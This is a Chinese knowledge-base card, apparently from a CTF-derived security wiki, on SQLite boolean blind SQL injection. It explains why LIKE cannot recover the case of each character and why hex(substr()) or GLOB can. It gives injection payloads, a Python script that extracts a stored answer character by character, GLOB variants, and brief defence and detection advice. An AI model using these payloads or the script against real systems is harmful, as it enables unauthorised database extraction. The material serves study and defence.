---
id: web-generic-sqli-sqlite-blind-hex-glob-case-sensitive
title: SQLite 布尔盲注的大小写陷阱：LIKE 对 ASCII 不区分大小写，改用 hex(substr()) 或 GLOB 精确比较逐字符提取
type: scenario
domain: web
path: web/generic/sqli
technique: sqlite-blind-case-sensitive-hex-glob
tags:
- web
- sqli
- sqlite
- blind
- boolean-blind
- glob
- hex
- case-sensitive
- login
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1417
  verified_at: '2026-12-20T10:03:02+08:00'
  notes: 已对照原文与截图核对：机制、前提、步骤与 PoC 一致；无未验证点
url: /docs/web/generic/sqli/web-generic-sqli-sqlite-blind-hex-glob-case-sensitive/
draft: false
kb_aliases:
- SQLite GLOB 盲注
- hex(substr()) 盲注
- LIKE 大小写不敏感
- SQLite 大小写盲注
- 布尔盲注 区分大小写
---

## 一句话结论

SQLite 的 `LIKE` 对 ASCII 默认不区分大小写：用它做逐字符盲注只能确认“是某个字母”，却分不清 `A` 与 `a`，而应用层的答案比对（`$answer == $CANARY`）区分大小写。改用 `hex(substr((select ...),j,1))=hex('c')`（或区分大小写的 `GLOB 'c*'`）比较，才能逐字符准确提取答案并用原始大小写提交通过。

## 原理

- **盲注 oracle**：查询 `SELECT * FROM answers WHERE answer='$answer'` 后，PHP 逻辑为——`$answer` 与真实答案完全相等 → 直接给 flag（"Perfect!"）；查询返回行 → "You are so close."；无行 → "Wrong."。因此 `answer=1' or <布尔条件> -- ` 只要条件为真就有行返回（"You are so close."），为假则 "Wrong."，构成布尔盲注 oracle。
- **SQLite LIKE 的大小写行为**：SQLite 的 `LIKE` 运算符对 ASCII 字母默认大小写不敏感（等价于 `PRAGMA case_sensitive_like = OFF`），所以 `substr(...,1,1) LIKE 'a'` 对 `'A'` 也成立；盲注时逐位猜 `'a'~'z'` 会永远命中小写分支，爆出的字符串全是小写，无法还原真实大小写。
- **VARCHAR 等值比较却区分大小写**：SQLite 默认 `BINARY` 排序规则下 `answer = 'Rx'` 与 `'rx'` 不等，应用层 PHP `==` 也区分大小写。用 LIKE 爆出的“小写答案”直接 POST 会得到 "Wrong."，看起来像“答案对了却过不去”。
- **hex(substr()) 绕过**：`hex(substr((select answer from answers limit 1 offset 0),j,1))` 返回该字符的十六进制 ASCII 码，比较 `= hex('c')` 精确匹配大小写。脚本遍历每个位置与每个候选字符（`ascii_letters+digits`），命中时 HTTP 响应包含 "You" 即记录。
- **GLOB 也可用**：SQLite 的 `GLOB` 区分大小写（`'A' GLOB 'a'` 为假），可用 `substr((select ...),j,1) GLOB 'c'` 或 `answer GLOB 'prefix*'` 做前缀/单字符判定；`GLOB` 的通配符是 `*`/`?`/`[...]`，不是 `%`/`_`。
- **为什么脚本遍历 99 个位置**：`for j in range(1, 99)`，每位置遍历候选字符，若某位置所有字符都不命中（`cnt == j`）则说明到字符串末尾，跳出循环。

## 触发条件

- SQLite 后端，存在把用户输入拼接进查询的接口（登录、答题、查询），未参数化。
- 页面响应能区分“条件为真/假”（行存在与否的提示文案、状态码、长度差异）。
- 真实值含大小写混合字符，且应用/数据库对最终值做区分大小写的比较。
- 没有 sleep 等时间盲注原语时，普通布尔盲注即可完成提取；原文环境无任何过滤。

## 利用步骤

1. 在输入框填 `1' or 1=1 -- ` 与 `1' and 1=0 -- `，对比响应文案（分别出现 "You are so close." 与 "Wrong."）确认注入点与 oracle。
2. 确认库为 SQLite（报错信息、`sqlite_version()`、常见部署）。
3. 确定目标子查询：例如 `select answer from answers limit 1 offset 0`（先猜表名/列名，或用 `sqlite_master`）。
4. 逐位置 j=1..N、逐字符 c∈`ascii_letters+digits` 发送：
   `answer=1' or hex(substr((select answer from answers limit 1 offset 0),{j},1))=hex('{c}') -- `；
   响应含 "You" 即命中，拼出该字符。
5. 某一位置全部候选字符都不命中时视为结束（或先用 `length((select ...))` 判长度）。
6. 用提取出的原始大小写字符串作为 `answer` 直接提交（不带注入），得到 flag/通过。
7. 如需自动化：requests 循环 + `if 'You' in r.content`（注意每次从响应体区分 oracle），可参考下方 PoC。

## PoC

```python
import requests
from string import ascii_letters, digits

URL = "http://target/answer2.php"
result = ""
for j in range(1, 99):
    hit = False
    for c in ascii_letters + digits:
        payload = "1' or hex(substr((select answer from answers limit 1 offset 0),{},1))=hex('{}') -- ".format(j, c)
        r = requests.post(URL, data={"answer": payload}, timeout=10)
        if "You" in r.text:          # "You are so close." 表示条件为真
            result += c
            hit = True
            break
    if not hit:
        break
print(result)

# 用提取到的原始大小写字符串正常提交
print(requests.post(URL, data={"answer": result}, timeout=10).text)
```

GLOB 变体（同样大小的布尔 oracle）：

```text
answer=1' or substr((select answer from answers limit 1 offset 0),1,1) GLOB 'A' -- 
answer=1' or (select answer from answers limit 1 offset 0) GLOB '41A*' -- 
```

## 变体与关联

- **比较方式**：`hex(substr(...))=hex('c')`、`substr(...) GLOB 'c'`、`CAST(substr(...) AS BLOB)=CAST('c' AS BLOB)` 均为区分大小写；只用 `substr(...)='c'` 或 `LIKE 'c'` 会踩大小写坑。
- **前缀式盲注**：`GLOB 'prefix*'` 一次确认前缀是否匹配，可按字符集逐位扩展；大小写敏感。
- **时间盲注替代**：SQLite 无 `sleep`，可用 `randomblob(N)` 制造延时（见 [[web-generic-sqli-sqlite-metadata-enumeration-randomblob-timeblind]]）。
- **同类陷阱对照**：MySQL 下等值比较/排序规则也可能不区分大小写，需用 `ORD()/ASCII()` 还原（[[web-generic-sqli-blind-ascii-case-restore-login]]）；本卡是 SQLite 下用 `hex()`/`GLOB`。
- **关联**：[[web-generic-sqli-sqlite-boolean-blind-tab-bypass]]（SQLite 布尔盲注与字符提取）、[[web-generic-sqli-blind-filter-bypass-functions]]（无 sleep/被过滤时的替代原语）。
- **边界**：参数化查询、对查询结果做服务端限速/锁定、统一响应文案（无 oracle）时该手法失效。

## 检测与防御

- **修复**：参数化查询（`prepare`/`bindValue`），不要把输入拼进 WHERE；答案比对放服务端并统一错误提示。
- **加固**：对同一会话/IP 的答题请求做速率限制与失败锁定；不要在响应中区分“接近/错误”；使用随机化 token 绑定答题会话。
- **检测**：请求参数中出现 `or`、`substr`、`hex`、`glob`、`--` 等特征；同一接口短时间内大量仅差一个字符的请求；正则监控 base64/hex 比较表达式。
